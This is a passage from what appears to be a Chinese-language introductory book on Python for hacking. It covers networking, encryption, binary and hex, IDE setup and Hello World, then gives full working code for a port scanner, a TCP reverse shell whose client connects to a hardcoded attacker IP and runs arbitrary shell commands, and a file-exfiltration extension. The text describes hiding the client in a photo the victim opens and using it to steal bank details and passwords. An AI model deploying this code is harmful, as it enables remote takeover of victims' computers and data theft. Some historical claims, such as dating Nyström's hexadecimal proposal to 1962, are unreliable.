| 数据 | | | | | | | |

基本上，它收集数据并添加自己的头部信息。然后将其封装在 IP 数据包中，并发送到目的地。它不保证会到达正确的地方，如果没有及时响应，它会重传或放弃。因为它使用不涉及握手的简单方法，所以开销很低。

既然我们知道了如何在互联网上通信，让我们来谈谈加密。我们将快速介绍安全套接字层（SSL）和传输层安全（TLS）。这些是用于上网冲浪的常见加密类型。你知道当你在网址旁边看到那个漂亮的锁时吗？是的，这意味着存在某种带有验证证书的加密。这些证书称为 SSL/TLS 证书，与 HTTPS 协议一起使用。就浏览互联网而言，它有几个步骤。

使用这种加密可以混淆你和服务器之间的流量，并有助于防止信息被拦截。然而，并非不可能破解。

这种加密使用公钥和私钥组合。这称为公钥加密（非对称加密）。所以，有人有一个他们保密的私钥，并分发一个公钥。现在人们可以用公钥加密发送消息。然而，只有拥有私钥的人才能读取这些消息。比特币和其他加密货币使用相同的方法来生成他们的钱包。任何人都可以给你发送比特币，但只有你可以访问这些资金——因为，只有你拥有私钥。

在本章中，我们涵盖了一些网络基础知识，包括 IP 是什么、两种通信协议（TCP/IP 和 UDP/IP）以及加密简介。

你将在最后几章中使用这些信息来编写你的 Python 程序，并理解这些程序内部发生了什么。

## 第四章：过程式还是面向对象

既然你已经掌握了前进所需的工具，现在是时候学习编程语言、解释器是什么以及如何编写和编译程序了。本章的重点是理论。然而，你也会动手实践！

我们第一次看到编程语言是在一段时间前。1942 年，康拉德·楚泽创建了一种名为 Plankalkül 的语言。它存储可以重复调用以执行常见操作的代码块。FORTRAN（公式翻译）是第一种商业上可用的编程语言，由 IBM 的一个团队（约翰·巴克斯）于 56 年开发。

就像生活中的任何事物一样，编程语言也有分类。我们有高级编程语言，如 Python、C++ 和 Java。然后我们有低级语言，如汇编和机器码。

高级编程语言最接近人类语言。它们基本上允许你以类似人类的方式编写逻辑程序，然后将其编译成低级语言以供执行。主要优点是程序员可以专注于问题的本质，以及如何逻辑高效地解决问题。然后编译器使其对机器友好。高级语言不依赖于机器，可以在大多数机器或操作系统上运行。

低级语言往往更高效，在特定机器或硬件集上运行得更好。然而，它们更难编写，也更难调试。

高级语言可以分为解释型语言和编译型语言。解释型语言是不需要编译成机器指令的编程语言。它们不是直接在机器上运行，而是被翻译/解释。编译型语言是被翻译（编译）的语言

### 编程语言概述

编程语言可以分为解释型语言和编译型语言。

**解释型语言**是像Python（可以是两者之一）、Java、Perl、Ruby和PHP这样的语言。下图是该过程的一个示例。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_58_0.png)

**编译型语言**是像C、C++和C#这样的语言。下图是该过程的一个示例。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_58_1.png)

现在你对编程语言（如解释型或编译型代码/语言）有了更多了解，我们可以深入探讨一些更深入的内容。这就是脚本语言和编程语言之间的区别。它们非常相似，但存在区别。人们经常互换使用这些术语，老实说，这不必太担心。让我们首先说明，所有脚本语言确实都是编程语言。然而，并非所有编程语言都是脚本语言。正如我们之前所涵盖的，有解释型语言和编译型语言。脚本语言是解释型的。而编程语言是编译型的。

早期编程语言变得流行时，它们用于构建软件（如MS Word）。这些软件是从编程语言编译而来的。然而，随着开发速度加快，添加了脚本语言以增加功能，而无需重新编译整个软件包。现在我们有游戏、软件和操作系统同时使用两者。它们会构建一个可以编译的核心系统/软件/引擎，然后使用脚本语言进行额外的开发。

最明显的例子之一是网络浏览器。你打开/执行一个网络浏览器（Chrome、Firefox、Edge或Brave），然后访问网站。当你访问一个网站时，它开始加载页面。服务器和你的网络浏览器都会运行脚本，使网络应用程序功能得以实现。这些脚本（即JS、PHP）由网络浏览器和服务器解释。

你看这一切是如何联系在一起的，它将变得更加宏大。我们将探讨过程式编程和面向对象编程（OOP）之间的区别。

你知道我提到过IBM在1956年创建的FORTRAN语言吗？那是一种过程式编程语言。它是一种结构化编程模型，建立在调用过程的概念之上。这些过程被称为：例程、子例程或函数。它基本上基于执行一系列计算步骤的概念。

带你来到这里的语言是Python。Python是一种OOP语言。OOP是一种基于对象概念的模型。这些对象包含代码，如属性和方法。有许多不同类型的OOP语言。然而，最常见的是基于类的。基于类的语言将对象创建为类的实例。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_61_0.png)

现在你知道了什么是编程语言，我们需要了解二进制和十六进制。这只是一个快速回顾，以便你有足够的知识来理解你所看到的内容。

包括二进制在内的数字历史有点混乱。二进制的痕迹可以追溯到公元前2世纪的印度（甚至可能更早）。一位名叫Pingala的学者创建了一个用于描述韵律的系统。它的工作原理类似于摩尔斯电码。有古埃及人在乘法中使用它的例子。然而，现代二进制系统可以追溯到17世纪的戈特弗里德·莱布尼茨。许多人说他在这二进制算术中看到了*创造的形象*。二进制将计算分解为简单的真/假、是/否、开/关操作。这些操作位于计算机系统的物理层。微处理器基本上由数十亿（甚至数万亿）个晶体管组成。每个晶体管充当一个开关（想象电灯开关）。

关于数学和格式。计算机的二进制可以分为以下分类。每个比特是1或0 > 一个半字节是四个比特 [0001] > 这导致一个字节，即两个半字节或八个比特 [000 0001]。要将十进制（基数10）转换为二进制（基数2），你需要将数字除以2，余数就是二进制数字。

**数学计算**

```
10 / 2  = 5    r0
 5 / 2  = 2    r1
 2 / 2  = 1    r0
 1 / 2  = 0    r1

1010
```

二进制到十进制的反向操作通过为二进制数字中的位置分配权重值来工作。然后你将该位置的数字乘以权重值。然后将结果相加。

**数学计算**

```
1    0    1    0
2³   2²   2¹   2⁰

0 x 2⁰ = 0
1 x 2¹ = 2
0 x 2² = 0
1 x 2³ = 8

10
```

由于这种数学计算和格式化为字节，我们将得到以下从零到十的图表。

| 十进制 | 二进制 |
|---|---|
| 0 | 0000 0000 |
| 1 | 0000 0001 |
| 2 | 0000 0010 |
| 3 | 0000 0011 |
| 4 | 0000 0100 |
| 5 | 0000 0101 |
| 6 | 0000 0110 |
| 7 | 0000 0111 |
| 8 | 0000 1000 |
| 9 | 0000 1001 |
| 10 | 0000 1010 |

这是计算机系统中使用的二进制的基础。我们将继续讨论十六进制（hex）及其用途。

基数16或十六进制发明于法国，大约在公元770年。传说中有一位著名的巫师名叫Mervin。他是查理曼国王的顾问。他每只手有八根手指，这使他能够比其他人更快地计数（这一说法的真实性受到质疑，但确实是一个很好的故事）。

从传说到英雄，我们有约翰·威廉斯·尼斯特罗姆。他是一位美国土木工程师（出生于瑞典）。1962年，他提议从十进制转换为十六进制。这一改变将改变从我们如何称重到时钟和日历如何工作的一切。由于缺乏对数学本身的解释，它从未被采纳。但是，在1963年（有争议，可能在63年到65年之间），IBM将十六进制引入计算机科学。

十六进制通过向数字添加字母A-F来工作。正如你从下表中看到的。你数到十五，然后就像在十进制中一样继续计数。

| 十进制 | 二进制 | 十六进制 |
| :--- | :--- | :--- |
| 0 | 0000 0000 | 0 |
| 1 | 0000 0001 | 1 |
| 2 | 0000 0010 | 2 |
| 3 | 0000 0011 | 3 |
| 4 | 0000 0100 | 4 |
| 5 | 0000 0101 | 5 |
| 6 | 0000 0110 | 6 |
| 7 | 0000 0111 | 7 |
| 8 | 0000 1000 | 8 |
| 9 | 0000 1001 | 9 |
| 10 | 0000 1010 | A |
| 11 | 0000 1011 | B |
| 12 | 0000 1100 | C |
| 13 | 0000 1101 | D |
| 14 | 0000 1110 | E |
| 15 | 0000 1111 | F |

十六进制主要用于计算机科学中的汇编语言和机器码等语言。其他用途包括内存指针、网页颜色、MAC地址和错误代码都用十六进制表示。它之所以被使用，是因为它很容易转换为二进制，并且比十进制和二进制使用更少的空间来表示数字。

这是你需要了解的最后一点信息，然后我们将进入开发环境。

我将向你介绍基于Windows系统的PyCharm和用于Kali Linux的IDLE。这些是我们将用于Python的开发环境（IDE）。但有趣的是，你可以在记事本中编写Python脚本。IDE本质上是你的编程环境工作区。它允许你设置项目和调试代码。其中一些具有实时调试功能和语法（语言规则）自动建议。在我们安装IDE之前，我们将安装Python（v3.10）。

在你的Windows 10虚拟机上，导航到 *python.org/downloads/windows/* 并下载 *Windows installer (64-bit)*。下载完成后运行安装程序，确保你已设置路径。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_67_0.png)

然后选择 *Install Now* 选项。如果提示你允许，请单击“是”。你将

然后会弹出*安装进度*窗口。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_68_0.png)

完成后，系统会提示你*禁用路径长度限制*。请执行此操作以防止将来出现问题。然后你可以关闭安装程序。重启虚拟机，然后打开*CMD*，输入*py*，再输入*exit()*。你也可以使用*python -V*：

```
C:\Users\Owner>py
Python 3.10.1 (tags/v3.10.1:2cd268a, Dec  6 2021, 19:10:37) [MSC v.1929 64 bit (AMD64)] on win32
Type "help", "copyright", "credits" or "license" for more information.
>>> exit()

C:\Users\Owner>_
```

接下来，在Kali中，我们将通过在终端中执行以下操作来安装Python。首先，我们更新软件源并升级系统软件。

```
┌──(kali㉿kali)-[~]
└─$ sudo apt update && sudo apt upgrade
```

然后我们安装一些可能最终需要的依赖项。

```
sudo apt install wget build-essential libncursesw5-dev \
libssl-dev libsqlite3-dev tk-dev libgdbm-dev libc6-dev libbz2-dev libffi-dev
```

接下来，我们从Python官网获取Python安装包。

```
wget https://www.python.org/ftp/python/3.10.0/Python-3.10.0.tgz
```

现在，我们解压归档文件中的内容。

```
tar xzf Python-3.10.0.tgz
```

然后，我们导航到从归档文件中解压出的文件夹。

```
cd Python-3.10.0
```

接下来，是时候为编译准备源代码了。

```
./configure --enable-optimizations
```

现在，我们编译源代码并安装Python（可能需要使用sudo提权）。

```
make altinstall
```

所有这些完成后，我们必须在终端中使用*python -V*（也可以使用python3.10 -V）命令检查系统上安装的Python版本。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_70_0.png)

现在，我们已经在两台虚拟机上安装并验证了Python。是时候在两台虚拟机上安装我们的IDE了。

我们将从JetBrains的PyCharm开始。他们制作了一些我个人最喜欢的多语言IDE，并且总是提供免费版本。

在你的Windows 10虚拟机中打开Edge浏览器，并导航到：[jetbrains.com/pycharm/](jetbrains.com/pycharm/)

![](img/b8aa3a658fc105ab7c8f81194080bcf6_70_1.png)

下载完成后，运行安装程序。点击*下一步*，直到你到达*安装选项*窗口。选择所有可用的选项。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_71_0.png)

继续点击窗口，直到你到达安装窗口。根据你的系统速度，安装可能需要一些时间。完成后，系统会提示你重启。现在就重启。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_72_0.png)

在Kali上，打开终端并运行命令`sudo apt install idle3`，然后在提示时输入你的密码。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_72_1.png)

安装完成后，重启系统。这不是必需的，但我们刚刚安装了Python和IDLE，重启一下也无妨。你可以使用`shutdown -r`命令从终端重启。

现在，我们离编写第一个Python程序已经非常接近了。Windows 10和Kali都应该已经重启并准备好进入我们的IDE。

在Windows 10 (win10)上，打开PyCharm。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_73_0.png)

现在，点击*新建项目*按钮 ![新建项目按钮](button.png) 并选择一个位置来存储项目。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_73_1.png)

然后点击屏幕右下角的*创建*按钮。现在它会显示一个预构建的项目。在我们的教程中，我们将删除其中的大部分内容，并创建一个典型的*Hello World*项目。但是，请在这里稍等，然后切换到Kali。

在Kali中，点击*开始*按钮 ![开始按钮](icon) 并搜索*IDLE*。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_74_0.png)

点击它打开。你将看到IDLE shell。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_75_0.png)

现在，转到*文件*，然后点击*新建文件*。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_75_1.png)

好了，现在两者都准备好让你编写一些大师级的代码了（开玩笑的，哈哈。还没到那一步，但我们会达到的）。

我不会声称知道这个传说的起源。也不会声称知道它的历史。但是，故事是这样的（围坐在数字篝火旁）……我相信在某个地方，可能是在博物馆、零件箱或回收中心，有一台电脑知道*Hello World*的真正起源。我第一次听说这个程序时大约十四岁。当时我坐在计算机科学课上，我们正要学习BASIC。当老师给我们第一行要写的代码时，我们听到了一个故事：第一台使用穿孔卡片编程的计算机运行的程序就是hello world。但其他资料说它起源于1973年Brian Kernighan编写的一本C语言编程书中。尽管起源可能模糊不清，但其重要性是真实的。*Hello World*程序演示了基本语法和输出。

现在轮到你用这个程序进入传奇世界了。在PyCharm中，你将编写以下几行代码。

```
if __name__ == '__main__':
    hello_world('Hello World')
```

这里发生的是，你有一个条件语句（if语句），它检查文件名是否为“main”，如果是，则运行函数“hello_world”，并传入一个包含文本“Hello World”的字符串。编写完成后，我们必须定义这个函数。将函数放在条件语句之上。这确保了函数在任何可能调用它的代码之前被加载。

```
def hello_world(message):
    print(message)
```

这段代码定义了函数“hello_world”，该函数有一个名为“message”的变量。下一行是你的输出。它将输出这个变量。这个变量现在保存着你从main传递过来的信息。

这是一个解释什么是变量的好时机。我不知道你是否还记得基础代数。然而，那是我第一次了解变量的地方。变量是一个字母或一系列字母，它代表信息。在编程中，你将使用变量来存储重要信息以备后用。想想公式c² = a² + b²。勾股定理中的每个字母都是一个变量。你使用字母作为占位符，直到你准备好使用数值信息。编程中也是一样的（感谢收听我的TED演讲，哈哈）！

我知道，你想运行这个程序。嗯，我说你应该运行！就像我旧的索尼随身听上有一个播放按钮▶，我会按下它看看会发生什么。如果你正确遵循了说明，你应该会得到类似以下的结果。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_78_0.png)

如果它没有正确运行，不要太担心。可能存在语法错误，是时候调试你的代码了！如果它运行正确，你可以打开你的Kali虚拟机并在IDLE中编写相同的代码。

在Kali中，将你创建的文件保存在一个文件夹中（我在桌面上创建了一个名为hello_world的文件夹）。将文件保存为*main.py*，然后复制该程序。它应该看起来类似于这样：

```
def hello_world(message):
    print(message)

if __name__ == '__main__':
    hello_world('Hello World')
```

代码应该与你之前编写的代码完全相同。只是在不同的虚拟计算机上。保存后，你可以按*F5*运行，或通过顶部的*运行*菜单运行。输出应该类似于：

![](img/b8aa3a658fc105ab7c8f81194080bcf6_79_0.png)

好了，你已经成为编写*Hello World*程序的大师了。因为你编写的不是带有图形用户界面的程序，所有的输入和输出都将由shell或命令控制台处理。老实说，当你编写自己的漏洞利用程序时，这就是你所需要的。

在本章中，你学习了编程的基础知识。包括什么是编程语言、不同类型的语言、一点关于二进制和十六进制的知识，以及编写你的第一个程序。下一章我们将进入一些更复杂的内容。别担心，这会很有趣。事实上，这正是你购买这本书的初衷。

## 第五章：在虚拟机上开始漏洞利用

老实说，我对这一章感到兴奋。这是我一直在等待的章节

现在开始编写。既然我们已经完成了所有基础内容，接下来将编写三个程序。这些程序将涵盖你从前面章节学到的所有知识，并将其付诸实践。我知道我们设置了两个独立的集成开发环境（IDE）。不过，我通常编写代码的方式是在我的主个人电脑（PC）上完成，然后将代码复制到其他机器上。这样更便于调试。你可以按照自己的方式来。现在就像学骑自行车时拆掉了辅助轮（别担心，就像你的父母一样——我仍然会扶着你的背，防止你摔倒）。

那么，我们有三个程序要编写。第一个是端口扫描器。第二个是TCP反向shell，第三个是反向shell的扩展。

我们要编写的第一个程序是端口扫描器。什么是端口扫描器？嗯，端口扫描器用于确定特定网络上哪些端口是开放的。通过了解哪些端口是开放的，你就知道哪些端口可以发送或接收数据。这对于测试网络安全或加固网络安全非常重要。

在端口扫描器中，我们将从导入 *socket* 模块开始。然后创建 *PortScanner* 类。

```python
import socket

class PortScanner:
```

现在我们将设置第一个函数/方法。第一个是 *set_target*，它有一个全局变量和一个名为target的输入，用于IP地址。

然后我们将设置端口范围，包括高端口和低端口。我们将使用一个函数来分割它们，分割符是连字符 -。

```python
@staticmethod
def set_target():
    global target
    target = input('Enter the Targets IP Address: ')

@staticmethod
def set_range():
    global portrange
    global lowport
    global highport
    portrange = input('Enter the targets port range to scan (ie 5-200): ')
    lowport = int(portrange.split('-')[0])
    highport = int(portrange.split('-')[1])
```

最后一个函数是 *scan_ports*，我们使用for循环遍历所有端口，然后检查端口的状态（开放或关闭）。最后，在完成时关闭连接。

```python
def scan_ports():
    print('Scanning the host machine: ', target, ' from port ', lowport, ' to port ', highport)

    for port in range(lowport, highport):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        status = s.connect_ex((target, port))
        if status == 0:
            print('*** Port ', port, ' - OPEN ***')
        else:
            print('*** Port ', port, ' - CLOSED ***')
        s.close()
```

然后我们以检查是否在主文件中结束。接着从我们的类创建对象，并按照顺序调用我们的函数。

```python
if __name__ == '__main__':
    ps = PortScanner()

    ps.set_target()
    ps.set_range()
    ps.scan_ports()
```

现在是时候测试一下了。我使用了谷歌的IP地址（172.217.1.14），并扫描端口78-84。

```
Enter the Targets IP Address: 172.217.1.14
Enter the targets port range to scan (ie 5-200): 78-84
Scanning the host machine: 172.217.1.14 from port 78 to port 84
*** Port 78 - CLOSED ***
*** Port 79 - CLOSED ***
*** Port 80 - OPEN ***
*** Port 81 - CLOSED ***
```

看到了吗，端口80是开放的。这是一个非常基础的扫描器，但它确实涵盖了我们需要的一些基本信息。首先是导入库。这就是import语句的作用。定义我们的类和嵌入的方法。最后创建一个对象并访问函数。接下来，我们将开始编写TCP反向shell。

现在我们转向TCP反向shell。如果你还记得第三章我们介绍TCP/IP时，那么这些知识现在就派上用场了。我们将设置一个服务器和一个客户端。客户端将接收命令并将信息发送回服务器。你将从服务器本身发出命令。

然而，你可能会问，什么是TCP反向shell？我知道我第一次写的时候也这么问过。事实上，有时我甚至在代码上挣扎过。主要是因为我的第一个是用Python 2.7写的，后来不得不为Python 3.10修改代码。想象一下你需要帮助某人解决他们的电脑问题。但是，你离得太远，无法提供现场支持，或者他们无法把电脑送到你家或办公室。所以，你指导他们下载TeamViewer。现在，你就可以远程访问他们的电脑了！太好了，现在你可以解决他们所有的问题。现在，把自己想象成一个攻击者。你想访问一台主机；但是，你不想在现场并拥有物理访问权限。所以，你让他们下载一张照片。当他们打开照片时，一个客户端被启动，突然你的服务器被唤醒，你现在就可以远程访问他们的计算机了。

嗯，这就是我们用TCP反向shell要构建的东西。不过，要让它工作有一个过程。你首先必须建立连接，一旦连接建立，你需要能够向客户端发送命令并让客户端执行它们。客户端获取命令并为机器解释它们。然后它将反馈发送给服务器。我们将在代码本身中表达所有这些功能。所以，现在是时候写第一行代码了！

```python
import socket

BUFFER_SIZE = 1024
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
```

在前六行代码中，我们有一个 *import*。这个导入将引入 *socket* 依赖。这个库包含了我们将要建立的所有连接的函数。在第三行，我们设置了一个 *BUFFER_SIZE = 1024* 变量/常量。每个数据包都将适合这个缓冲区大小限制。然后在第四行，我们将设置连接本身。

出于学术目的，我将把服务器包装在一个类中。这样你就可以看到面向对象编程（OOP）将如何实现。此外，它将为你将来实际创建自己的类库以供调用做好准备。

然后我们有了服务器类的开头：

```python
class RSServer:

    # lets the attacker server listen on the specified port number
    @staticmethod
    def server_binder(hostname, port_number):
        server.bind((hostname, port_number))
        print("\nListening for connection...")
        server.listen(5)

    # listening for connections
    @staticmethod
    def client_connection_receiver():
        while True:
            # receive connection from target client
            client, client_address = server.accept()

            if client is not None:
                break
        print("\nConnection established to target\n $reverse_shell: ", end="")
        return client
```

在第七行，你会看到我们定义了一个类 *class RSServer:*：这是Python中表示类的方式。我们有两个静态方法。这些 *server_binder* 用于设置主机，在我们的例子中是 *Local Host*，以及默认指定的端口 *80*。然后它将监听连接，直到连接建立。然后 *client_connection_receiver* 会在连接建立时通知你。然而，在此之前它会一直寻找连接。这里很酷的代码是一个循环。这个特定的循环是一个while循环。在本例中，我们将其设置为 *True*。这意味着它将循环，直到满足 *client* 的条件。所以，如果有一个客户端对象（连接已建立），它将通过代码行 *break* 退出循环。

现在我们进入接下来的几行代码。这些行包含发送和接收数据的代码，以及处理我们要发送的命令。

在第二十九行，我们定义了 *send_data* 方法。这个方法包含数据和客户端连接。我们以UTF-8标准将数据发送给客户端。还记得TCP连接解释中的SYN和ACK吗？嗯，我们在这里使用它。它检查ACK，然后从客户端接收数据。然后它将接收到的信息打印到控制台。

在第三十九行，我们有 *receive_data* 函数/方法。它利用循环来获取数据。一旦数据被接收，它就打印响应。

现在是命令处理器。它区分了获取文件和其他命令。所以基本上，如果命令字符串包含单词 *file*，就尝试获取文件。否则，它将发送命令。

### 服务器端代码

```python
# connects to the client being targeted
def send_data(self, data, client):
    client.send(bytes(data, 'utf-8'))
    ack = client.recv(BUFFER_SIZE)
    if ack == b'ACK':
        # print("Data received at target end")
        self.receive_data(client)
    else:
        print("\nAck.\n$reverse_shell: ", end="")

@staticmethod
def receive_data(client):
    response = ""
    while True:
        received_data = client.recv(BUFFER_SIZE)
        received_data = received_data.decode('utf-8')
        response = response + received_data
        if len(received_data) < BUFFER_SIZE:
            break
    print(response + "\n$reverse_shell: ", end="")

def command_handler(self, client):
    data = str(input())
    try:
        data.index('file')
        self.file_handler(client, data)
        return
    except:
        pass
    self.send_data(data, client)
```

接下来是 *file_handler* 方法。在第六十一行，我们将从客户端获取一些文件。这个方法/函数的工作方式与 *send_data* 方法类似。不过，它增加了一些特色。

```python
def file_handler(self, client, command):
    client.send(bytes(command, 'utf-8'))
    ack = client.recv(BUFFER_SIZE)
    if ack == b'ACK':
        pass
    data_splits = command.split(' ')
    mode = data_splits[2]
    if mode == 'r':
        self.receive_data(client)

    elif mode == 'w' or mode == 'a':

        print("\nenter QUIT to end data transfer")
        while True:
            data = str(input("--> "))
            client.send(bytes(data, 'utf-8'))
            if data == 'QUIT':
                break
        self.receive_data(client)
```

这个方法的主要区别在于，它会将命令拆分成两部分。这是为了将文件本身与命令分开。

现在我们有了主方法。你首先应该注意到的是，它从类中创建了一个对象。我们称之为 *srv*，然后设置默认端口为80。我们在这里使用一个循环来处理菜单和程序本身。在文件的最后，你会注意到我们调用了主方法。这是为了启动整个程序。没有它，我们只会得到一个程序已执行的通知，仅此而已。

```python
def main():
    srv = RSServer()
    port = 80

    while True:
        menu = input("\nWould you like to continue [y/n]? ")

        if menu == "y":
            iText = input("\nChoose the port [default is 80]> ")
            if iText != "":
                port = iText

            srv.server_binder("localhost", int(port))

            # receive connection from target client
            client = srv.client_connection_receiver()

            while True:
                srv.command_handler(client)

main()
```

所以，这里的要点是，从 *def main()* 开始：我们创建了服务器对象。然后我们打开一个循环，它将永远运行。你可以设置要运行的端口。接着，我们将信息绑定到服务器，然后开始寻找连接。当连接建立后，我们从攻击者的PC/服务器接收命令。你可以发送像 *dir* 这样的通用命令或编辑文件。

接下来我们要做的是编写客户端代码。这里你会看到一些熟悉的代码。比如导入语句。不过还有两个额外的导入。一个是 *subprocess*，另一个是OS模块。*BUFFER_SIZE* 和 *client* 与服务器端的类似。

```python
import socket
import subprocess
import os

BUFFER_SIZE = 1024
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
```

我们将在接下来的几行代码中声明类，然后设置连接。这里的连接信息将是静态的。包括你的服务器IP。我们之前已经设置好了。

```python
class RSClient:
    # connects with the attacker
    @staticmethod
    def client_connector():
        # connect to the attacker
        hostname = "192.168.179.11"
        port = 80
        while True:
            success = client.connect_ex((hostname, port))
            if not success:
                # connection established successfully
                break
```

就像在服务器端一样，我们会有发送和接收方法。这里我们甚至模拟了 *ACK* 的发送。

```python
def send_data(self, data):
    # receive data from the attacker server
    client.send(bytes(data, 'utf-8'))

def receive_data(self):
    # receive data from the attacker server
    response = ""
    while True:
        received_data = client.recv(BUFFER_SIZE)
        received_data = received_data.decode('utf-8')
        response = response + str(received_data)
        if len(received_data) < BUFFER_SIZE:
            break
    print("Received: " + response)
    # acknowledge receiving the data
    self.send_data("ACK")

    # do something on the data

    output = self.run_command(response)
    try:
        output = output.decode('utf-8')
    except:
        pass
    # send result back
    print(output)
    self.send_data("\n" + output)
```

接下来的这个方法用于处理目录导航。

```python
@staticmethod
def navigate_directory(command):
    destination_directory_path = command[command.index("cd") + 3:]
    print(destination_directory_path)
    os.chdir(destination_directory_path)
```

很多人在理解这个方法时会遇到困难。你必须将其拆分为两部分。第一部分是你的命令 *cd*，第二部分是你的目录路径。这将允许你更改目录。

接下来是我们的 *file_handler*。这再次将你的命令拆分为多个部分。第一部分是命令，第二部分是文件，第三部分是你将对文件执行的操作。

```python
@staticmethod
def file_handler(command):
    command_splits = command.split(" ")
    if len(command_splits) > 3:
        return "file command has more than two arguments."

    elif command_splits[0] != 'file':
        return "incorrect command"

    file_name = command_splits[1]
    mode = command_splits[2]

    try:
        file_object = open(file_name, mode)
    except Exception as e:
        return str(e)

    if mode == 'r':
        data_read = file_object.read()
        file_object.close()
        return data_read

    elif mode == 'w' or mode == 'a':
        response = ""
        while True:
            received_data = client.recv(BUFFER_SIZE)
            received_data = received_data.decode('utf-8')
            if received_data == "FILE_UPDATE_QUIT":
                break
            response = response + str(received_data) + "\n"
        file_object.write(response)
        file_object.close()
        return "Data written successfully"
```

这个函数将允许你读取和写入文件。

接下来是我们的命令处理器。就像我们需要发送命令一样，我们需要一个方法来解释我们的命令。

```python
def run_command(self, command):
    command = command.rstrip()

    try:
        command.index('cd')
        self.navigate_directory(command)
        return "Directory changed to: " + str(os.getcwd())
    except:
        pass

    try:
        command.index('file')
        output = self.file_handler(command)
        return output
    except:
        pass

    try:
        output = subprocess.check_output(command, stderr=subprocess.STDOUT, shell=True)
    except Exception as e:
        output = "Failed to execute command " + str(e)
    return output
```

所以，如果你发送 *cd*，它将运行那个方法；如果它收到 *file*，它将运行那个方法。如果它收到任何其他命令，它将尝试执行其他命令。

最后，我们有主方法。就像之前一样，它将在程序启动时被调用。

```python
def main():
    clnt = RSClient()
    # connect to the attacker
    clnt.client_connector()
    while True:
        clnt.receive_data()

main()
```

它是如何工作的？很高兴你问。基本上，当程序执行时，它会尝试与服务器建立连接。一旦服务器和客户端连接建立，它就等待命令。你从攻击机器发送一个命令，然后客户端运行它。当它获取到信息后，会将其发送到服务器，你可以在控制台中看到它。

现在你可以开始玩转它了！我首先喜欢运行的是 *dir* 命令。你应该会得到类似这样的结果：

是否要继续 [y/n]？ y

选择端口 [默认为 80]>

正在监听连接...

已建立到目标的连接
$reverse_shell: dir

F 盘的卷标是 Development
卷序列号为 1E8E-7F36

F:\Development\PyCharm\Reverse Shell\client 目录

2021-12-27  17:00    <DIR>          .
2021-12-27  17:00    <DIR>          ..
2021-12-27  17:00    <DIR>          .idea
2021-12-27  17:00             3,647 client
2021-12-27  17:00                14 test.txt
               2 个文件          3,661 字节
               3 个目录  620,997,210,112 字节可用

这为你提供了足够的信息进行快速侦察，并了解文件从何处执行。现在尝试运行 *ipconfig*，或 ping [www.google.com](http://www.google.com)。

正在 Ping www.google.com [142.251.41.68]，数据包大小为 32 字节：
来自 142.251.41.68 的回复：字节=32 时间=23ms TTL=120
来自 142.251.41.68 的回复：字节=32 时间=19ms TTL=120
来自 142.251.41.68 的回复：字节=32 时间=37ms TTL=120
来自 142.251.41.68 的回复：字节=32 时间=17ms TTL=120

142.251.41.68 的 Ping 统计信息：
    数据包：已发送 = 4，已接收 = 4，丢失 = 0 (0% 丢失)，
往返行程的估计时间（以毫秒为单位）：
    最短 = 17ms，最长 = 37ms，平均 = 24ms

$reverse_shell: |

你在那里也获得了一些信息。而且，它确实有效！那么编辑 *test.txt* 文件呢。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_98_0.png)

看看，它有效。实际上效果相当好。你可以进行一些更改。你可以添加一个用于抓取文件或发送文件的函数。你也可以进一步简化代码。

不过，要这样做，嗯。这正是我接下来要向你展示的。本章的第三部分正是如此。扩展 TCP 反向 shell。我们将实现文件传输。不过，为什么要添加文件传输功能呢？嗯，如果你发现一个包含大量银行信息或用户名和密码的文本文件怎么办？作为攻击者，你难道不想将它们传输出去吗？嗯，这将允许我们这样做。这个文件传输将允许我们从客户端接收我们的 *test.txt*。

我们必须做的第一件事是在客户端导入另一个库。这个库将是 *tqdm*。

```python
import socket
import tqdm
import subprocess
import os
```

然后我们还需要添加另一个变量！*SEPARATOR = "<SEPARATOR>"*。

```python
BUFFER_SIZE = 1024
SEPARATOR = "<SEPARATOR>"
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
```

从那里，我们将对 *file_handler* 进行一些更改。我们要从第 84 行移除 *a* 选项。然后创建一个全新的模式。它将是 *elif mode == 'a':*

```python
if mode == 's':
    # get the file size
    filesize = os.path.getsize(file_name)

    # send the filename and file size
    client.send(f'{file_name}{SEPARATOR}{filesize}'.encode())

    # start sending the file
    progress = tqdm.tqdm(range(filesize), f"Sending {file_name}", unit="B", unit_scale=True, unit_divisor=1024)
    with open(file_name, "rb") as f:
        while True:
            # read the bytes from the file
            bytes_read = f.read(BUFFER_SIZE)
            if not bytes_read:
                # file transmitting is done
                break
            client.sendall(bytes_read)
            # update the progress bar
            progress.update(len(bytes_read))
```

在这里，我们将获取文件大小，然后将进度发送到服务器。一旦进度到达服务器，我们将打开文件。然后将文件发送到服务器，并更新进度。

这些是客户端的主要更改。代码不是太多，对吧？现在转到服务器端。

在服务器端，我们将导入相同的库，然后添加 *SEPARATOR* 变量。完成后，我们需要添加文件传输方法。

```python
@staticmethod
def receive_file(client):
    received = client.recv(BUFFER_SIZE).decode()
    filename, filesize = received.split(SEPARATOR)
    # remove absolute path if there is
    filename = os.path.basename(filename)
    # convert to integer
    filesize = int(filesize)
    # start receiving the file from the socket
    # and writing to the file stream
    progress = tqdm.tqdm(range(filesize), f"Receiving {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    with open(filename, "wb") as f:
        while True:
            # read 1024 bytes from the socket (receive)
            bytes_read = client.recv(BUFFER_SIZE)
            if not bytes_read:
                # nothing is received
                # file transmitting is done
                break
            # write to the file the bytes we just received
            f.write(bytes_read)
            # update the progress bar
```

